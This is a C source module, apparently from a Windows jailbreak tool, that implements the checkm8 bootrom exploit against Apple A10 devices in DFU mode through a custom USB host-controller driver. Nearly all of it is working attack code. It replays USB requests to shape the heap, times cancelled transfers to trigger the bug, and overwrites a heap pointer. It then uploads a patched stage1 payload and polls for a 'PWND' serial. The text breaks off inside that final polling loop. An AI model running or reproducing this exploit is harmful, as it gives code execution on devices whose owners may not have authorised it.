/* imagxhci_pwn.c - our own A10 checkm8 pwn (extracted from imagxhci/tool/xtest.c)
 * Part of turduswin / imagxhci. Licensed GPL-3.0 (imagxhci).
 * Modified 2026-12-29: extracted from xtest.c into a reusable module.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <winioctl.h>
#include "imagxhci_pwn.h"
#include "payload_yolo_a10_L.h"

static HANDLE h = INVALID_HANDLE_VALUE;
static unsigned short g_ctrl_to = 1500;
static unsigned long  g_ctrl_noretry = 0;
static unsigned long g_lastResid = 0;
static unsigned long g_lastRst = 0;
static unsigned short g_asyncDataLen = 0;
static unsigned long g_asyncSetupDelay = 0;
static unsigned long g_asyncSplitLen = 0;
static unsigned long g_asyncSplitDelayUs = 0;
static unsigned long g_asyncNoStatus = 0;
static unsigned long g_a5DelayUs = 250;
static unsigned long g_a5LastData[4] = {0};
static LARGE_INTEGER g_freq, g_t0;

typedef struct {
    unsigned char  rt, req;
    unsigned short val, idx, len;
    unsigned short dataLen;
    unsigned long  setupDelayUs;
    unsigned long  delayUs;
    unsigned long  outcc, outsent, outnt, outrestart, outresid;
    unsigned long  outdata[4];
    unsigned long  splitLen;
    unsigned long  splitDelayUs;
    unsigned long  noStatus;
} ASYNC_REQ;

static void tlog_row(int rt, int req, int val, int idx, int wlen, int dlen,
                     unsigned long cc, long long dur)
{
    (void)rt; (void)req; (void)val; (void)idx; (void)wlen; (void)dlen; (void)cc; (void)dur;
}
static void tlog_mark(const char *phase) { (void)phase; }

static unsigned long async_ctrl(int rt, int req, int val, int idx, int len,
                                const unsigned char *data, unsigned long delayUs,
                                unsigned long *sent);
static int do_ctrl(int rt, int req, int val, int idx, int len,
                   unsigned char *outbuf, unsigned long *pcc);
static int do_ctrl_out(int rt, int req, int val, int idx, int len,
                       const unsigned char *data, unsigned long *pcc);
static int do_ctrl_out_ex(int rt, int req, int val, int idx, int wlen,
                          const unsigned char *data, int dlen, int timeout,
                          unsigned long *pcc);
static int ioctl(DWORD code, void *in, DWORD inLen, void *out, DWORD outLen, DWORD *got);
static unsigned long rdreg(unsigned long off);
static int read_serial(char *out, int max);
static int a13_pwn_l(unsigned long port, int tether);

#define IMAG_XHCI_INIT   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x900, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_PORT   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x901, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_CTRL   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x902, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_STOP   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x903, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_LEAK   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x904, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_INFO   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x905, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_RDREG  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x906, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_WRREG  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x907, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_DUMP   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x908, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_NOOP   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x909, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_CMDTEST CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90A, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_CFGEP  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90B, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_EVALCTX CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90C, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_SETBSR  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90D, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_SETFLAGS CTL_CODE(FILE_DEVICE_UNKNOWN, 0x918, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_STATS   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x91B, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_REBUILD CTL_CODE(FILE_DEVICE_UNKNOWN, 0x917, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_PROBE   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90E, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_CAPS    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90F, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_STOPEP  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x910, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_SETADDR CTL_CODE(FILE_DEVICE_UNKNOWN, 0x911, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_ASYNC   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x912, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_CMDLOOP CTL_CODE(FILE_DEVICE_UNKNOWN, 0x913, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_SUBMIT  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x914, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_ABORT   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x915, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_BULK    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x916, METHOD_BUFFERED, FILE_ANY_ACCESS)

typedef struct {
    unsigned char  rt, req;
    unsigned short val, idx, len;      /* len = 写进 SETUP 的 wLength */
    unsigned long  timeout;
    unsigned long  outcc;
    unsigned long  outnt;
    unsigned long  dataLen;            /* 数据阶段实际长度；0 = 同 len（A5 溢出用） */
    unsigned long  outresid;           /* 传输事件原始 residual */
} CTRL_REQ;

typedef struct {
    unsigned long MaxSlots, MaxPorts, SlotId, Port, Connected;
    unsigned long CmdRingLo, EvtRingLo, DcbaLo, CrcrAtInit, CrcrNow, UsbStsNow, MaxScratch;
} INFO;

static long long now_us(void)
{
    LARGE_INTEGER c;
    QueryPerformanceCounter(&c);
    if (!g_freq.QuadPart) QueryPerformanceFrequency(&g_freq);
    if (!g_t0.QuadPart) g_t0 = c;
    return (long long)((c.QuadPart - g_t0.QuadPart) * 1000000LL / g_freq.QuadPart);
}

/* 忙等：checkm8 收尾的间隔是几百微秒，Sleep 的精度（15.6ms）差三个数量级 */
static void busy_us(unsigned long us)
{
    long long t0 = now_us();
    while (now_us() - t0 < (long long)us) { /* spin */ }
}

static int do_ctrl(int rt, int req, int val, int idx, int len,
                   unsigned char *outbuf, unsigned long *pcc)
{
    long long _t0 = now_us();
    static unsigned char buf[8192];
    CTRL_REQ q;
    DWORD got = 0;
    ZeroMemory(&q, sizeof(q));
    ZeroMemory(buf, sizeof(buf));
    q.rt = (unsigned char)rt; q.req = (unsigned char)req;
    q.val = (unsigned short)val; q.idx = (unsigned short)idx;
    q.len = (unsigned short)len;
    q.timeout = (unsigned long)(g_ctrl_to & 0xFFFF) | (g_ctrl_noretry ? 0x80000000UL : 0);
    int r = ioctl(IMAG_XHCI_CTRL, &q, sizeof(q), buf, sizeof(buf), &got);
    CTRL_REQ *rr = (CTRL_REQ *)buf;
    if (pcc) *pcc = rr->outcc;
    g_lastResid = rr->outresid;
    if (outbuf) memcpy(outbuf, buf + sizeof(CTRL_REQ), len > 0 && len < 4096 ? len : 0);
    tlog_row(rt, req, val, idx, len, len, (pcc ? *pcc : 0), now_us() - _t0);
    return r;
}

static void udelay(unsigned long us)
{
    LARGE_INTEGER f, a, b;
    QueryPerformanceFrequency(&f);
    QueryPerformanceCounter(&a);
    do { QueryPerformanceCounter(&b); }
    while ((unsigned long)((b.QuadPart - a.QuadPart) * 1000000ULL / f.QuadPart) < us);
}

static unsigned long async_ctrl(int rt, int req, int val, int idx, int len,
                                const unsigned char *data, unsigned long delayUs,
                                unsigned long *sent)
{
    long long _t0 = now_us();
    static unsigned char inbuf[64 + 4096];
    static unsigned char outbuf[64];
    ASYNC_REQ q;
    ZeroMemory(&q, sizeof(q));
    q.rt = (unsigned char)rt; q.req = (unsigned char)req;
    q.val = (unsigned short)val; q.idx = (unsigned short)idx;
    q.len = (unsigned short)len;
    q.dataLen = g_asyncDataLen ? g_asyncDataLen : (unsigned short)len;
    q.setupDelayUs = g_asyncSetupDelay;
    q.delayUs = delayUs;
    q.splitLen = g_asyncSplitLen;
    q.splitDelayUs = g_asyncSplitDelayUs;
    q.noStatus = g_asyncNoStatus;
    memcpy(inbuf, &q, sizeof(q));
    {
        int dl = q.dataLen;
        if (dl && data) memcpy(inbuf + sizeof(q), data, dl);
        DWORD g = 0;
        ioctl(IMAG_XHCI_ASYNC, inbuf, sizeof(q) + (dl ? dl : 0), outbuf, sizeof(outbuf), &g);
    }
    ASYNC_REQ *rr = (ASYNC_REQ *)outbuf;
    if (sent) *sent = rr->outsent;
    g_lastResid = rr->outresid;
    memcpy(g_a5LastData, rr->outdata, sizeof(g_a5LastData));
    g_lastRst = rr->outrestart;
    tlog_row(rt, req, val, idx, len, (int)rr->outsent, rr->outcc, now_us() - _t0);
    return rr->outcc;
}

static int read_serial(char *out, int max)
{
    static unsigned char b[512];
    unsigned char dd[18];
    unsigned long cc;

    out[0] = 0;
    /* 先读设备描述符拿 iSerialNumber —— A4 是 3，A6 是 4，不能写死 */
    ZeroMemory(dd, sizeof(dd));
    do_ctrl(0x80, 6, 0x0100, 0, 18, dd, &cc);
    unsigned idx = dd[16];
    if (idx == 0) return 0;

    ZeroMemory(b, sizeof(b));
    do_ctrl(0x80, 6, (0x03 << 8) | idx, 0x0409, 255, b, &cc);
    /* 传输失败、或者描述符长度不对，都换 0x040A 再试一次。
       A5（iPod touch 5）的 bootrom 只认 0x040A，给 0x0409 会返回无效数据，
       长度字段还偏偏大于 2，光看长度判断会漏掉。 */
    if ((cc != 1 && cc != 13) || b[0] <= 2 || (b[0] & 1)) {
        ZeroMemory(b, sizeof(b));
        do_ctrl(0x80, 6, (0x03 << 8) | idx, 0x040A, 255, b, &cc);
    }
    int n = b[0];
    if (n <= 2) return 0;
    int k = 0;
    for (int i = 2; i < n && k < max - 1; i += 2) {
        unsigned short ch = b[i] | (b[i + 1] << 8);
        out[k++] = (ch < 128) ? (char)ch : '?';
    }
    out[k] = 0;
    return k;
}

static int do_ctrl_out(int rt, int req, int val, int idx, int len, const unsigned char *data,
                       unsigned long *pcc)
{
    long long _t0 = now_us();
    static unsigned char inbuf[8192];
    static unsigned char outbuf[128];
    CTRL_REQ q;
    ZeroMemory(&q, sizeof(q));
    q.rt = (unsigned char)rt; q.req = (unsigned char)req;
    q.val = (unsigned short)val; q.idx = (unsigned short)idx;
    q.len = (unsigned short)len; q.timeout = 1500;
    memcpy(inbuf, &q, sizeof(q));
    if (len && data) memcpy(inbuf + sizeof(q), data, len);
    DWORD g = 0;
    ZeroMemory(outbuf, sizeof(outbuf));
    int r = ioctl(IMAG_XHCI_CTRL, inbuf, sizeof(q) + len, outbuf, sizeof(outbuf), &g);
    if (pcc) *pcc = ((CTRL_REQ *)outbuf)->outcc;
    g_lastResid = ((CTRL_REQ *)outbuf)->outresid;
    tlog_row(rt, req, val, idx, len, len, (pcc ? *pcc : 0), now_us() - _t0);
    return r;
}

static int ioctl(DWORD code, void *in, DWORD inLen, void *out, DWORD outLen, DWORD *got)
{
    DWORD g = 0;
    BOOL ok = DeviceIoControl(h, code, in, inLen, out, outLen, &g, NULL);
    if (got) *got = g;
    return ok ? 0 : (int)GetLastError();
}

static unsigned long rdreg(unsigned long off)
{
    unsigned long v = 0;
    ioctl(IMAG_XHCI_RDREG, &off, sizeof(off), &v, sizeof(v), NULL);
    return v;
}

/* 数据阶段长度可以超过 SETUP 里声明的 wLength。
   A5 的 checkm8 就靠这个：设备按 wLength 分配接收缓冲，
   总线上却多送一截，溢出的字节落进相邻的堆块。 */

static int do_ctrl_out_ex(int rt, int req, int val, int idx, int wlen,
                          const unsigned char *data, int dlen, int timeout,
                          unsigned long *pcc)
{
    long long _t0 = now_us();
    static unsigned char inbuf[8192];
    static unsigned char outbuf[128];
    CTRL_REQ q;
    DWORD g = 0;
    int r;

    ZeroMemory(&q, sizeof(q));
    q.rt = (unsigned char)rt; q.req = (unsigned char)req;
    q.val = (unsigned short)val; q.idx = (unsigned short)idx;
    q.len = (unsigned short)wlen;
    q.dataLen = (unsigned long)dlen;
    q.timeout = (unsigned long)(timeout & 0xFFFF) | (g_ctrl_noretry ? 0x80000000UL : 0);
    memcpy(inbuf, &q, sizeof(q));
    if (dlen && data) memcpy(inbuf + sizeof(q), data, dlen);
    ZeroMemory(outbuf, sizeof(outbuf));
    r = ioctl(IMAG_XHCI_CTRL, inbuf, sizeof(q) + dlen, outbuf, sizeof(outbuf), &g);
    if (pcc) *pcc = ((CTRL_REQ *)outbuf)->outcc;
    g_lastResid = ((CTRL_REQ *)outbuf)->outresid;
    tlog_row(rt, req, val, idx, wlen, dlen, (pcc ? *pcc : 0), now_us() - _t0);
    return r;
}

static unsigned char g_a9_iser = 4;

static void a9_put64(unsigned char *p, unsigned long long v) { memcpy(p, &v, 8); }

/* GET_STATUS：成功返回 1 并输出 6 字节（[0]=status, [4]=state） */
static int a9_status(unsigned char *st6)
{
    unsigned long cc = 0;
    ZeroMemory(st6, 6);
    do_ctrl(0xA1, 3, 0, 0, 6, st6, &cc);
    return (cc == 1 || cc == 13);
}

static int a9_stage_reset(void)
{
    static unsigned char z[0x40];
    unsigned char st[6];
    unsigned long cc = 0;
    memset(z, 0, sizeof(z));
    do_ctrl_out(0x21, 1, 0, 0, 16, z, &cc);
    printf("   [RESET] dnload16 cc=%lu\n", cc);
    if (!(cc == 1 || cc == 13)) return 0;
    do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
    printf("   [RESET] dnload0 cc=%lu\n", cc);
    if (!(cc == 1 || cc == 13)) return 0;
    a9_status(st);
    printf("   [RESET] st1=%u\n", st[4]);
    if (st[0] != 0 || st[4] != 6) return 0;
    a9_status(st);
    printf("   [RESET] st2=%u\n", st[4]);
    if (st[0] != 0 || st[4] != 7) return 0;
    a9_status(st);
    printf("   [RESET] st3=%u\n", st[4]);
    if (st[0] != 0 || st[4] != 8) return 0;
    do_ctrl_out(0x21, 1, 0, 0, 0x40, z, &cc);
    printf("   [RESET] dnload64 cc=%lu\n", cc);
    return (cc == 1 || cc == 13);
}

/* ---- minimal A10 chip table (used by a13L flow only) ---- */
typedef struct {
    const char *name;
    const char *cpid;
    unsigned int push;
    unsigned long long next;
} a13_chip_t;

static const a13_chip_t g_a13_chips[] = {
    { "A10", "CPID:8010", 0x7C0, 0x1800B0000ULL },
};

static const a13_chip_t *a13_find_chip(const char *ser)
{
    int i, n = (int)(sizeof(g_a13_chips) / sizeof(g_a13_chips[0]));
    for (i = 0; i < n; i++)
        if (strstr(ser, g_a13_chips[i].cpid)) return &g_a13_chips[i];
    return NULL;
}

static int a13l_reset(void)
{
    if (!a9_stage_reset()) { printf("   [L-RESET] 失败\n"); return 0; }
    return 1;
}

static int a13l_setup2(const a13_chip_t *c, unsigned long iser)
{
    static unsigned char zeros[0x800];
    unsigned long cc = 0, sent = 0;
    unsigned int push = c->push;            /* A10: 0x7C0（Linux 抓包：sent 0x40 + push 0x780 = 0x7C0） */
    unsigned long abort_us = 40;
    const char *e = getenv("A13L_ABORT");
    int i, k, ok = 0;

    if (e) abort_us = strtoul(e, NULL, 0);
    memset(zeros, 0, sizeof(zeros));

    /* 异步 DNLOAD(push+0x40=0x800) 取消后 sent < push，再用 00/00 补 push-sent，期望 STALL */
    for (i = 0; i < 80; i++) {
        long long _t0 = now_us(), _tp;
        sent = 0;
        cc = async_ctrl(0x21, 1, 0, 0, (int)push + 0x40, zeros, abort_us, &sent);
        _tp = now_us();
        if (sent < push) {
            unsigned long c2 = 0;
            int n = (int)(push - sent);
            do_ctrl_out_ex(0x00, 0, 0, 0, n, zeros, n, 100, &c2);
            printf("   [L-SETUP] #%d abort=%luus sent=0x%lX push %d cc=%lu%s (async %lldus, push %lldus)\n",
                   i + 1, abort_us, sent, n, c2, c2 == 6 ? " (STALL OK)" : "",
                   _tp - _t0, now_us() - _tp);
            if (c2 == 6) { ok = 1; break; }
        } else {
            printf("   [L-SETUP] #%d abort=%luus sent=0x%lX >= push 0x%X\n", i + 1, abort_us, sent, push);
        }
        Sleep(10);
        do_ctrl_out_ex(0x21, 1, 0, 0, 0x40, zeros, 0x40, 100, &cc);
        Sleep(10);
        abort_us += 100;
    }
    if (!ok) { printf("   [L-SETUP] 80 轮未命中\n"); return 0; }

    /* leak 循环：async 192（取到部分即取消）/ sync 64 超时（Linux 抓包只做一轮） */
    {
    const char *le = getenv("A13L_LEAKABORT");
    unsigned long leak_us = le ? strtoul(le, NULL, 0) : 40;
    for (k = 0; k < 500; k++) {
        unsigned long c2 = 0;
        long long _t0 = now_us(), _t1, _t2;
        sent = 0;
        cc = async_ctrl(0x80, 6, 0x0304, 0x040a, 192, NULL, leak_us, &sent);
        _t1 = now_us();
        g_ctrl_to = 1; g_ctrl_noretry = 1;
        do_ctrl(0x80, 6, 0x0304, 0x040a, 64, NULL, &c2);
        g_ctrl_noretry = 0;
        _t2 = now_us();
        g_ctrl_to = 1500;
        if (k < 12) printf("   [L-SETUP] leak #%d abort=%luus async_cc=%lu sent=0x%lX(%lldus) sync_cc=%lu(%lldus)\n",
                           k + 1, leak_us, cc, sent, _t1 - _t0, c2, _t2 - _t1);
        if (sent != 192 && (c2 == 0xFFFF0020ul || c2 == 26 || c2 == 4)) {
            printf("   [L-SETUP] leak-loop #%d sent=0x%lX leak_cc=%lu ok\n", k + 1, sent, c2);
            break;
        }
    }
    if (k >= 500) printf("   [L-SETUP] leak-loop 500 轮未停（继续）\n");
    }

    do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
    printf("   [L-SETUP] USBReqStall cc=%lu%s\n", cc, cc == 6 ? " (STALL OK)" : "");

    g_ctrl_noretry = 1;
    do_ctrl_out_ex(0x21, 4, 0, 0, 193, zeros, 193, 100, &cc);
    g_ctrl_noretry = 0;
    printf("   [L-SETUP] CLR_STATUS(193) cc=%lu\n", cc);
    Sleep(100);
    return 1;
}

static void a13l_trigger(const a13_chip_t *c, int tether)
{
    static unsigned char ow[0x30];
    static unsigned char stage1_t[0x8000];
    static const unsigned char *stage1 = g_yolo_stage1_L;
    const size_t total = sizeof(g_yolo_stage1_L);
    unsigned long cc = 0;
    size_t off;
    long long t0;
    int i;

    /* A10_TETHER=1：把 stage1 里 0xe2c 的 `mov w0,#0; mov w19,#0; br x8` 改成
       `mov w0,#4; mov w19,#4; br x8` —— 即 turdusra1n -t（mode 4）专用的
       "Applied FORCE_DFU patch"（反汇编 patchset.c:0x403df7）。cap2 抓的是 -D
       (mode 1) 的 stage1，缺这一处补丁。 */
    if (tether && total >= 0x1eb0) {
        memcpy(stage1_t, g_yolo_stage1_L, total);
        *(unsigned int *)(stage1_t + 0xe2c) = 0x52800080u; /* mov w0, #4 */
        *(unsigned int *)(stage1_t + 0xe30) = 0x52800093u; /* mov w19, #4 */
        /* turdusra1n -t 的 pf flag 是 0xD（-D 为 0x5）：generate_stage1 里
           (mode&0x100)!=0x100 时 patchflags |= 8，这里直接写到 0x1ea0 的 qword 槽 */
        if (tether) {
            *(unsigned long long *)(stage1_t + 0x1ea0) = 0xDULL;
            printf("   [L-TRIG] A10_TETHER: pf flag @0x1ea0 = 0xD\n");
        }
        stage1 = stage1_t;
        printf("   [L-TRIG] A10_TETHER: ForceDFU patch @0xe2c/0xe30 applied\n");
    }

    memset(ow, 0, sizeof(ow));
    a9_put64(ow + 0x28, c->next);

    for (i = 0; i < 2; i++) {
        long long _t0 = now_us();
        do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
        printf("   [L-TRIG] stall #%d cc=%lu%s (%lldus)\n", i + 1, cc, cc == 6 ? " (STALL OK)" : "", now_us() - _t0);
    }
    {
        long long _t0 = now_us();
        do_ctrl_out_ex(0x00, 0, 0, 0, 0x30, ow, 0x30, 100, &cc);
        printf("   [L-TRIG] overwrite 0x30 next=0x%llX cc=%lu%s (%lldus)\n", c->next, cc,
               cc == 6 ? " (STALL OK)" : "", now_us() - _t0);
    }

    printf("   [L-TRIG] stage1 %u bytes，4 包 async DNLOAD（每包 100ms 取消）\n", (unsigned)total);
    for (off = 0; off < total; off += 0x800) {
        size_t n = total - off;
        unsigned long sent = 0;
        if (n > 0x800) n = 0x800;
        t0 = now_us();
        g_asyncDataLen = (unsigned long)n;
        cc = async_ctrl(0x21, 1, 0, 0, (int)n, stage1 + off, 100000, &sent);
        g_asyncDataLen = 0;
        printf("   [L-TRIG] dnload %u/%u sent=0x%lX cc=%lu (%lldms)\n",
               (unsigned)(off + n), (unsigned)total, sent, cc, (now_us() - t0) / 1000);
    }
    {
        long long _t0 = now_us();
        g_ctrl_noretry = 1;
        do_ctrl_out_ex(0x21, 4, 0, 0, 0, NULL, 0, 0, &cc);
        g_ctrl_noretry = 0;
        printf("   [L-TRIG] abort cc=%lu (%lldus)\n", cc, now_us() - _t0);
    }
    /* 诊断：abort 后 ~120ms 内不碰 USB，只采样 PORTSC（MMIO），每 1ms 看一次变化。
       Linux 抓包：abort 后 ~0.03ms 设备断开（CCS=0），~28ms 后自己回来（CCS=1），
       再 110ms 后主机复位枚举出 PWND:[yolo]。这里看我们是不是同样的时间线。 */
    {
        unsigned long caplen2 = rdreg(0x00) & 0xFF;
        unsigned long psc_off = caplen2 + 0x400 + ((unsigned long)1 - 1) * 0x10;
        unsigned long last = 0xFFFFFFFFUL;
        long long ps0 = now_us();
        while (now_us() - ps0 < 120000) {
            unsigned long v = rdreg(psc_off);
            if (v != last) {
                printf("     [PS] +%lldms PORTSC=0x%08lX CCS=%lu PLS=%lu PED=%lu CSC=%lu\n",
                       (now_us() - ps0) / 1000, v, v & 1, (v >> 5) & 0xF, (v >> 1) & 1, (v >> 17) & 1);
                last = v;
            }
            udelay(500);
        }
    }
}

/* 命令入口：apwn13L <port> —— Linux turdusra1n 实测流程复刻；成功特征：串号变 PWND:[yolo] */
/* Linux turdusra1n 抓包里，端口复位重枚举之后 / setup 之后 / trigger 之前的
   标准请求序列。bootrom 的 DFU/标准请求处理会分配、释放堆块，checkm8 的堆布局
   依赖这些请求留下的空闲链表状态，所以必须逐条复刻（dev8=setup 前，dev9=trigger 前）。 */
static char g_enum_cc[64];   /* 枚举标准请求的完成码序列，用于对照抓包（应全为 1/13） */
static void a13l_cc_add(unsigned long cc)
{
    char b[8];
    int n = (int)strlen(g_enum_cc);
    sprintf(b, "%lu,", cc);
    if (n + (int)strlen(b) < (int)sizeof(g_enum_cc) - 1) strcat(g_enum_cc, b);
}
static void a13l_std_in(unsigned short val, unsigned short idx, unsigned short wlen)
{
    static unsigned char tmp[512];
    unsigned long cc = 0;
    if (wlen > sizeof(tmp)) wlen = sizeof(tmp);
    do_ctrl(0x80, 6, val, idx, wlen, tmp, &cc);
    a13l_cc_add(cc);
}
static void a13l_setcfg(void)
{
    unsigned long cc = 0;
    do_ctrl(0x00, 9, 1, 0, 0, NULL, &cc);
    a13l_cc_add(cc);
}
static void a13l_enum_pre_setup(void)
{
    a13l_std_in(0x0100, 0, 18);
    a13l_std_in(0x0200, 0, 25);
    a13l_std_in(0x0304, 0x0409, 255);
    a13l_setcfg();
    a13l_setcfg();
    a13l_setcfg();
    a13l_std_in(0x0100, 0, 18);
    a13l_std_in(0x0304, 0x0409, 256);
    printf("   [L-ENUM pre-setup] cc=%s\n", g_enum_cc);
    g_enum_cc[0] = 0;
}
static void a13l_enum_pre_trigger(void)
{
    a13l_std_in(0x0100, 0, 18);
    a13l_std_in(0x0200, 0, 9);
    a13l_std_in(0x0200, 0, 25);
    a13l_std_in(0x0300, 0, 255);
    a13l_std_in(0x0303, 0x0409, 255);
    a13l_std_in(0x0302, 0x0409, 255);
    a13l_std_in(0x0304, 0x0409, 255);
    a13l_setcfg();
    a13l_std_in(0x0305, 0x0409, 255);
    Sleep(110);              /* 抓包这里隔了 ~123ms */
    a13l_setcfg();
    a13l_std_in(0x0100, 0, 18);
    a13l_std_in(0x0304, 0x0409, 256);
    printf("   [L-ENUM pre-trigger] cc=%s\n", g_enum_cc);
    g_enum_cc[0] = 0;
}

/* ---- apwn13L 成功率统计：每次结果追加到 exe 同目录 apwn13l_stats.txt ----
   行格式：时间<TAB>apwn13L<TAB>ok:... / fail:... / nodfu / skip:...
   只有 ok* 和 fail* 计入成功率；nodfu/skip 不算尝试。 */
static void pwn_stat_path(char *buf, size_t n)
{
    char exe[MAX_PATH];
    char *slash;
    DWORD m = GetModuleFileNameA(NULL, exe, MAX_PATH);
    if (m == 0 || m >= MAX_PATH) { _snprintf(buf, n, "apwn13l_stats.txt"); buf[n - 1] = 0; return; }
    slash = strrchr(exe, '\\');
    if (slash) slash[1] = 0; else exe[0] = 0;
    _snprintf(buf, n, "%sapwn13l_stats.txt", exe);
    buf[n - 1] = 0;
}

static void pwn_stat_log(const char *result)
{
    char path[MAX_PATH + 64];
    char line[512];
    FILE *f;
    SYSTEMTIME st;
    int total = 0, ok = 0, fail = 0, other = 0;

    pwn_stat_path(path, sizeof(path));
    GetLocalTime(&st);
    f = fopen(path, "a");
    if (f) {
        fprintf(f, "%04d-%02d-%02d %02d:%02d:%02d\tapwn13L\t%s\n",
                st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond, result);
        fclose(f);
    }
    f = fopen(path, "r");
    if (f) {
        while (fgets(line, sizeof(line), f)) {
            char *tab = strrchr(line, '\t');
            if (!tab) continue;
            tab++;
            if (strncmp(tab, "ok", 2) == 0) { ok++; total++; }
            else if (strncmp(tab, "fail", 4) == 0) { fail++; total++; }
            else other++;
        }
        fclose(f);
    }
    if (total > 0) {
        printf("[apwn13L-STATS] 成功 %d/%d (%.1f%%)  fail=%d  nodfu/skip=%d  -> %s\n",
               ok, total, 100.0 * ok / total, fail, other, path);
    }
}

static int a13_pwn_l(unsigned long port, int tether)
{
    unsigned long die[2];
    char ser[256];
    const a13_chip_t *c;
    unsigned char dd[18];
    unsigned long cc = 0;
    int i;

    die[0] = port; die[1] = 0x103;
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(300);

    /* 复刻 Linux 抓包里设备插入后的完整请求历史（checkm8 的堆布局依赖它）：
       kernel 枚举（0100/18, 0200/9, 0200/25）→ irecovery 打开（setcfg, 0100/18, 0304/256） */
    {
        static unsigned char sb[512];
        unsigned long sc2 = 0;
        int n, kk, i2;
        a13l_std_in(0x0100, 0, 18);
        a13l_std_in(0x0200, 0, 9);
        a13l_std_in(0x0200, 0, 25);
        a13l_setcfg();
        a13l_std_in(0x0100, 0, 18);
        ZeroMemory(sb, sizeof(sb));
        do_ctrl(0x80, 6, 0x0304, 0x0409, 256, sb, &sc2);
        ZeroMemory(ser, sizeof(ser));
        n = sb[0]; kk = 0;
        for (i2 = 2; i2 < n && kk < (int)sizeof(ser) - 1; i2 += 2) {
            unsigned short ch = (unsigned short)(sb[i2] | (sb[i2 + 1] << 8));
            ser[kk++] = (ch < 128) ? (char)ch : '?';
        }
        ser[kk] = 0;
        printf("[L-PRE] enum cc=%s serial_cc=%lu len=%d\n", g_enum_cc, sc2, n);
        g_enum_cc[0] = 0;
    }
    if (!ser[0]) { printf("[apwn13L] 读不到设备串号\n"); pwn_stat_log("nodfu"); return 1; }
    printf("[apwn13L] %s\n", ser);
    c = a13_find_chip(ser);
    if (!c) { printf("[apwn13L] 目前只支持 A10 (CPID:8010)\n"); pwn_stat_log("skip:chip"); return 1; }
    if (strstr(ser, "PWND:[")) { printf("  已经是 pwned DFU\n"); return 0; }

    g_a9_iser = 4;   /* A10 (8010) 的 iSerialNumber */

    printf("[1/3] RESET\n");
    if (!a13l_reset()) { pwn_stat_log("fail:reset"); return 2; }

    Sleep(20);
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(150);
    a13l_enum_pre_setup();
    printf("[2/3] SETUP\n");
    if (!a13l_setup2(c, g_a9_iser)) { pwn_stat_log("fail:setup"); return 3; }

    Sleep(100);
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(150);
    a13l_enum_pre_trigger();
    printf("[3/3] TRIGGER\n");
    a13l_trigger(c, tether);

    printf("等 PWND:[yolo]（最多 ~20s）\n");
    for (i = 0; i < 40; i++) {
        unsigned long pd[4] = {0, 0, 0, 0};
        die[1] = 0x103;
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), pd, sizeof(pd), NULL);
        Sleep(250);
        ZeroMemory(ser, sizeof(ser));
        read_serial(ser, sizeof(ser));
        printf("  wait[%2d] stg=%lu sc=%lu: %s\n", i + 1, pd[0], pd[2], ser[0] ? ser : "(空)");
        if (strstr(ser, "PWND:[")) { printf("  OK: %s\n", ser + (strstr(ser, "PWND:[") - ser)); pwn_stat_log("ok:yolo"); return 0; }
